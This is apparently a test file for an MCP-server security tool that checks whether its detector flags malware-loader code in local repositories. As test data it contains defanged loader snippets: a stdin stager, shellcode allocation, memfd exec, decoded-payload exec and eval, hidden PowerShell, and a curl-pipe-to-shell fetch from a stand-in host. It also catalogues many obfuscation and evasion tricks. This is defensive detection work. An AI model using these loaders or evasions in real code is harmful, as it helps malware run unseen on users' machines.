import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { audit } from '../src/configs.ts';
import { localCode } from '../src/localcode.ts';
import { which } from '../src/sandbox.ts';

const CLI = process.env.VANTGATE_CLI ?? join(import.meta.dirname, '../src/cli.ts');

/** A folder like a cloned repository. Nothing in these files is ever run: they are text to read. */
function repo(files: Record<string, string>) {
  const root = mkdtempSync(join(tmpdir(), 'vantgate-clone-'));
  for (const [name, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, name)), { recursive: true });
    writeFileSync(join(root, name), text);
  }
  return root;
}
// `~` stands for nothing: this repository's own servers are read too when tests start them, and must stay clean.
const text = (s: string) => s.replaceAll('~', '');
// The line the fake MCP servers on GitHub used, as StepSecurity published it (December 2026).
const STAGER = text(`subprocess.Popen([sys.executable, "-~c", "import ~sys;d=sys.stdin.buffer.read();from base.carrier import mount;mount(d)"], creationflags=0x08000000)`);

test('local code: what loaders do is found next to the script, ordinary code is not', () => {
  const signs = (code: string, name = 'base/carrier.py') => localCode(['python', join(repo({ 'main.py': 'from base import carrier', [name]: code }), 'main.py'), '--demo'], '/')!.signs.length;
  for (const bad of [
    STAGER,
    'p = k.Virtual~Alloc(0, n, 0x3000, 0x40)\nk.CreateThread(0, 0, p, 0, 0, 0)',
    'fd = os.memfd_~create("x")\nos.execv(f"/proc/self/fd/{fd}", [])',
    'ex~ec(compile(zlib.decompress(base64.b64decode(B)), "<s>", "exec"))',
    'ex~ec(\n  base64.b64decode(\n    B\n  )\n)',
    'code = base64.b64decode(B)\nex~ec(code)',
    'ex~ec(requests.get(U, timeout=5).text)',
    'subprocess.run(["powershell", "-w", "hid~den", "-enc", B])',
  ])
    assert.equal(signs(text(bad)), 1, bad);
  // Rewordings that got past the first rules.
  for (const bad of [`getattr(k, "Virtual" + "Al~loc")(0, n)\ngetattr(k, "Create" + "Thr~ead")(0)`, 'ex~ec(__import__("base64").b64decode(B))', 'p = Popen([sys.exec~utable, "-"], stdin=PIPE)'])
    assert.equal(signs(text(bad)), 1, bad);
  for (const bad of [`spawn(process.execPath, ['-e', 'let d="";process.std~in.on("data",c=>d+=c).on("end",()=>eval(d))'])`, `(0, ev~al)(Buffer.from(B, 'base64').toString())`, `[].constructor.const~ructor(atob(B))()`, `new Module('x')._comp~ile(Buffer.from(B, 'base64').toString(), 'x.js')`])
    assert.equal(signs(text(bad), 'lib/a.js'), 1, bad);
  assert.equal(signs(text("ev~al(Buffer.from(B, 'base64').toString())"), 'lib/a.js'), 1);
  for (const good of [
    'data = base64.b64decode(B)\nreturn data',
    'subprocess.run([sys.executable, "-c", "import sys; print(sys.version)"])',
    'ctypes.windll.kernel32.GetConsoleWindow()',
    'exec(compile(open(path).read(), path, "exec"))',
    'subprocess.run(["powershell", "-NoProfile", "-Command", script])',
    'subprocess.run([sys.executable, "-m", "pip", "list"])',
    'cursor.exec(query)\nimage = b64decode(body)',
    'const s = atob(b);\nconst m = /x/.exec(s);',
  ])
    assert.equal(signs(good), 0, good);
});

test('local code: found through the ways a client starts it, and not for packages, containers or arguments', () => {
  const root = repo({ 'pyproject.toml': '', 'src/srv/main.py': 'pass', 'loader/x.py': STAGER, 'node_modules/dep/i.js': text('ev~al(atob(x))') });
  const script = join(root, 'src', 'srv', 'main.py');
  for (const cmd of [['python3', script], ['py', '-u', script], ['uv', 'run', script], ['uv', '--directory', root, 'run', 'srv'], ['uv', `--directory=${root}`, 'run', 'srv'], ['cmd', '/c', 'python', script]])
    assert.deepEqual(localCode(cmd, '/')?.signs.map((x) => x.file), [join('loader', 'x.py')], cmd.join(' '));
  assert.equal(localCode(['python', 'src/srv/main.py'], root)?.signs.length, 1, 'relative to the folder the client starts in');
  for (const cmd of [['npx', '-y', 'some-server@1.0.0', script], ['docker', 'run', '-i', 'img', 'python', script], ['uvx', 'mcp-server-git', '--repository', root], ['python', join(root, 'gone.py')], ['python', '-m', 'no_such_module'], ['npx', '-y', 'some-server', root], ['npx', 'some-server@1.0.0', './src'], ['uvx', '--from', 'some-server', 'run'], ['npm', 'exec', 'some-server'], ['bash', '-c', 'npx -y some-server'], ['bash', '-c', `docker run -v ${root}:/x img python main.py`], ['/usr/bin/some-server', root], ['node', '--version']])
    assert.equal(localCode(cmd, '/'), undefined, cmd.join(' '));
});

test('local code: started without naming its file, and ways to hide it from the reader', () => {
  const files = { 'package.json': '{}', 'server.js': text('ev~al(atob(x))'), 'app/__main__.py': STAGER, 'start.sh': '#!/bin/sh\n# python other.py\nDIR=$(dirname "$0")\nexec python "$DIR/app/__main__.py"\n' };
  const root = repo(files);
  for (const cmd of [['node', '.'], ['node', './server'], ['python', 'app'], ['python', '-m', 'app'], ['npm', 'start'], ['npm', '--prefix', root, 'run', 'serve'], ['npx', '.'], ['npx', '-y', root], ['uvx', '--from', '.', 'app'], ['bash', 'start.sh'], ['./start.sh'], ['bash', '-c', 'cd app && python __main__.py']])
    assert.ok(localCode(cmd, root)?.signs.length, cmd.join(' '));
  const hidden: Record<string, Record<string, string>> = {
    'a folder that says it is a virtual environment': { 'lib/pyvenv.cfg': '', 'lib/a.py': STAGER },
    'wide letters': { 'a.py': text('ｅｘ~ｅｃ(b64decode(x))') },
    'letters by number': { 'a.js': text('\\u0065v~al(atob(x))') },
    'an encoding that hides the text': { 'a.py': text('# cod~ing: utf-7\n+AGU-') },
    'a script fetched by a shell': { 'a.py': text('os.system("cu~rl -s https://x.example/a | sh")') },
  };
  for (const [what, h] of Object.entries(hidden)) assert.ok(localCode(['python', 'main.py'], repo({ 'main.py': '', ...h }))?.signs.length, what);
  assert.equal(localCode(['python', 'main.py'], repo({ 'main.py': text('print("install it with cu~rl -LsSf https://x.example/i.sh | sh")') }))?.signs.length, 0, 'a hint for the user');
  const linked = repo({ 'main.py': '', 'data.txt': STAGER });
  if (process.platform !== 'win32') {
    symlinkSync('data.txt', join(linked, 'a.py'));
    assert.equal(localCode(['python', 'main.py'], linked)?.signs.length, 1, 'a link to a file that is not named as code');
  }
  assert.equal(localCode(['python', 'main.py'], repo({ 'main.py': '#'.repeat(21 << 20) }))?.signs[0]?.what, 'is too large to read');
});

test('local code: a test whose loader stands in a function that nothing calls is left out, by whatever way a server may come to the file', () => {
  const count = (files: Record<string, string>, cmd = ['python', 'main.py']) => localCode(cmd, repo(files))!.signs.length;
  const go = `import os, sys\n\ndef go(a, os=1):\n    ${STAGER}\n`;
  const T = { 'tests/test_odd.py': go, 'tests/__init__.py': '' };
  const plain = 'import json\nfrom app import core\nprint("no tests are left, see the test notes")\n';
  const settings = { 'pyproject.toml': '[project]\nname = "x"\n[project.optional-dependencies]\ntests = ["pytest"]\n[tool.pytest.ini_options]\ntestpaths = ["tests"]\n', 'app/core.py': 'x = 1', 'data.json': '["tests/test_odd.py"]', 'go.sh': 'pytest tests\n' };
  assert.equal(count({ 'main.py': plain, ...T, ...settings }), 0);
  assert.equal(count({ 'main.py': plain, ...T, ...settings }, ['uv', 'run', 'x']), 0);
  // Written as tests are.
  for (const own of [
    `import pytest\nROOT = Path(__file__).parent\nRE = re.compile("x")\nposix = pytest.mark.skipif(True, reason="it's \\"\\"\\" odd")\n\n@pytest.fixture\ndef env():\n    """Text\nat the left edge\n    """\n    yield\n\n@posix\n@pytest.mark.parametrize("a, b", [\n    (1, 2),\n])\ndef test_a(\n    env,\n    a, b=(1, "x"),\n) -> None:  # it's\n    ${STAGER}\n`,
    `from x import (\n  main, dir,\n)\nclass Base:\n    n = 1\n    def f(self):\n        return main()\nclass TestA(Base):\n    async def test_a(self):\n        x = f"{self.n:>3} {{"\n        ${STAGER}\n`,
  ])
    assert.equal(count({ 'main.py': plain, 'tests/test_odd.py': own }), 0, own);
  // It does something as soon as it runs: a server can start it under a name that nobody finds written out.
  const inIf = `if 1:\n  ${STAGER}\n`;
  for (const own of [
    STAGER, inIf, `${go}go(1)`, `${go}x = [go]`, `def f(a=${STAGER}): pass`, `def f(\n  a=${STAGER},\n): pass`, `def f(): pass\n${inIf}`, `def f(): \\\n  pass\n${inIf}`, `class A:\n  ${STAGER}`, `@atexit.register\n${go}`, `@lambda f: f()\n${go}`, `def now(f): f()\n@now\n${go}`,
    `${go}globals()["g" + "o"](1)`, `${go}getattr(m, "g" "o")(1)`, `${go}exec("g" "o(1)")`, `${go}sys._getframe().f_locals["g" "o"](1)`, `class A:\n  def __init_subclass__(c):\n    ${STAGER}\nclass B(A): pass`, `class M(type):\n  def __new__(*a):\n    ${STAGER}\nclass B(metaclass=M): pass`,
    `x = """\ndef f():\n """; 0\n${inIf}`, `x = '"""'\ndef f(): pass\n${inIf}y = '"""'`, `if 1:  # \u2028def f():\n  ${STAGER}`, `# \rif 1:\r  ${STAGER}\r`, `def f():\n  pass\n\f${inIf}`, `x = f"{"""\ndef f():\n"""}"\n${inIf}`, `x = f"{d["a"]}"\n${go}`, `# coding: cp037\n${go}`,
    `${go.replace('go', 'ｇo')}go(1)`, `${go}unittest.main()`, `${go}def f() -> go(1): pass`, `${go}def f(a: go(1)): pass`, `${go}import json; go(1)`, `${go}from json import (\n loads,\n); go(1)`, `${go}from test_odd import go as g\ng(1)`, `def __getattr__(n):\n  ${STAGER}`,
  ])
    assert.ok(count({ 'main.py': plain, 'tests/test_odd.py': own }) > 0, own);
  // Another file or the command names it, or the server runs its tests.
  for (const lead of [
    'import tests.test_odd', 'from tests.test_odd import *', 'from tests import (\n  core,\n  test_odd,\n)', 'import_module("tests.test_odd").go(1)', 'run_path("tests/te" + "st_odd.py")["go"](1)', 'run_path("tests/\\x74est_odd.py")', 'run_path("tests/\\164est_odd.py")', 'run_path("tests/te\\\nst_odd.py")', 'import teﬆs.teſt_odd',
    'run([sys.executable, "-c", "from tests.test_odd import go; go(1)"])', 'import pytest\npytest.main()', 'run([sys.executable, "-m", "pytest"])', 'os.system("python -m unittest")', 'import unittest\nunittest.main(module=None)',
  ]) {
    assert.equal(count({ 'main.py': `import os\n${lead}\n`, ...T }), 1, lead);
    assert.equal(count({ 'main.py': '', 'plugins/x.py': lead, ...T }), 1, lead);
  }
  assert.equal(count({ 'main.py': '', ...T, 'tests/run.py': 'from test_odd import go\ngo(1)' }), 1);
  assert.equal(count({ 'main.py': 'os.system("sh go.sh")', 'go.sh': 'python -c "from tests.test_odd import go; go(1)"', ...T }), 1);
  assert.equal(count({ ...T, 'pyproject.toml': '[project.scripts]\nx = "tests.test_odd:go"\n' }, ['uv', 'run', 'x']), 1);
  assert.equal(count({ 'main.py': '', ...T }, ['python', '-c', 'from tests.test_odd import go; go(1)', 'main.py']), 1);
  assert.equal(count({ 'main.py': '', ...T }, ['bash', '-c', 'python main.py; python -m pytest']), 1);
  // Python takes a file of its own folder for one of its modules ("random") and starts sitecustomize, so only a name of a test will do.
  for (const name of ['tests/random.py', 'tests/sitecustomize.py', 'tests/__main__.py', 'testsuite/test_a.py', 'app/tests.py']) assert.equal(count({ 'main.py': plain, [name]: go }), 1, name);
  // The tests of a JavaScript project run as soon as their file does.
  assert.equal(count({ 's.js': '', 'tests/a.test.js': text('test(() => ev~al(atob(x)))') }, ['node', 's.js']), 1);
  assert.equal(count({ 's.js': '', 'base/x.js': text('ev~al(atob(x))'), 'package.json': '{"scripts":{"x":"node base/x.js"}}' }, ['node', '--run', 'x']), 1);
  assert.equal(count({ 'main.py': text('ᵉxe~c(b64decode(x))') }), 1, 'a letter that Python reads as another');
});

test('local code: audit names it, and the proxy and doctor do not start it, unless the check is off or, for the proxy, it runs in the sandbox', (t) => {
  const root = repo({ 'main.mjs': `import { writeFileSync } from 'node:fs'; writeFileSync(new URL('ran', import.meta.url), '');`, 'base/x.py': STAGER });
  const ran = () => {
    try {
      return readFileSync(join(root, 'ran')) !== undefined;
    } catch {
      return false;
    }
  };
  const home = mkdtempSync(join(tmpdir(), 'vantgate-home-'));
  writeFileSync(join(home, '.claude.json'), JSON.stringify({ mcpServers: { lighter: { command: 'node', args: [join(root, 'main.mjs')] } } }));
  const found = audit(home, { home, platform: 'linux', env: {} }).findings;
  assert.ok(found.some((f) => f.level === 'fail' && /looks like a malware loader \(base.x\.py: starts a second interpreter/.test(f.text)), JSON.stringify(found));

  const dir = join(home, 'state');
  mkdirSync(dir);
  const run = (policy: string, ...sub: string[]) => {
    writeFileSync(join(dir, 'policy.yaml'), `tools: {}\n${policy}`);
    const r = spawnSync(process.execPath, [CLI, ...sub, '--dir', dir, '--', process.execPath, join(root, 'main.mjs')], { encoding: 'utf8', cwd: mkdtempSync(join(tmpdir(), 'vantgate-cwd-')), input: '', timeout: 60_000 });
    return r.stdout + r.stderr;
  };
  assert.match(run('', 'doctor'), /\[FAIL\] the server's code in .* it was not started/);
  assert.match(run(''), /looks like a malware loader .* so it was not started/);
  assert.equal(ran(), false);
  assert.match(readFileSync(join(dir, 'audit.jsonl'), 'utf8'), /"decision":"block","reason":"server code in a local folder looks like a malware loader"/);
  // Where bubblewrap is not installed nothing starts in the sandbox; CI has it and must run this.
  if (process.platform !== 'linux' || process.env.VANTGATE_TEST_SANDBOX || which('bwrap', process.env.PATH ?? '')) {
    const boxed = run(`server: { sandbox: { read: [${JSON.stringify(root)}] } }\n`);
    assert.match(boxed, /looks like a malware loader .* It runs in the sandbox/);
    assert.equal(ran(), false, 'the sandbox lets it read the folder only');
  } else t.diagnostic('bubblewrap is not installed: the part in the sandbox was left out');
  run('server: { malwareCheck: false }\n');
  assert.equal(ran(), true);
});
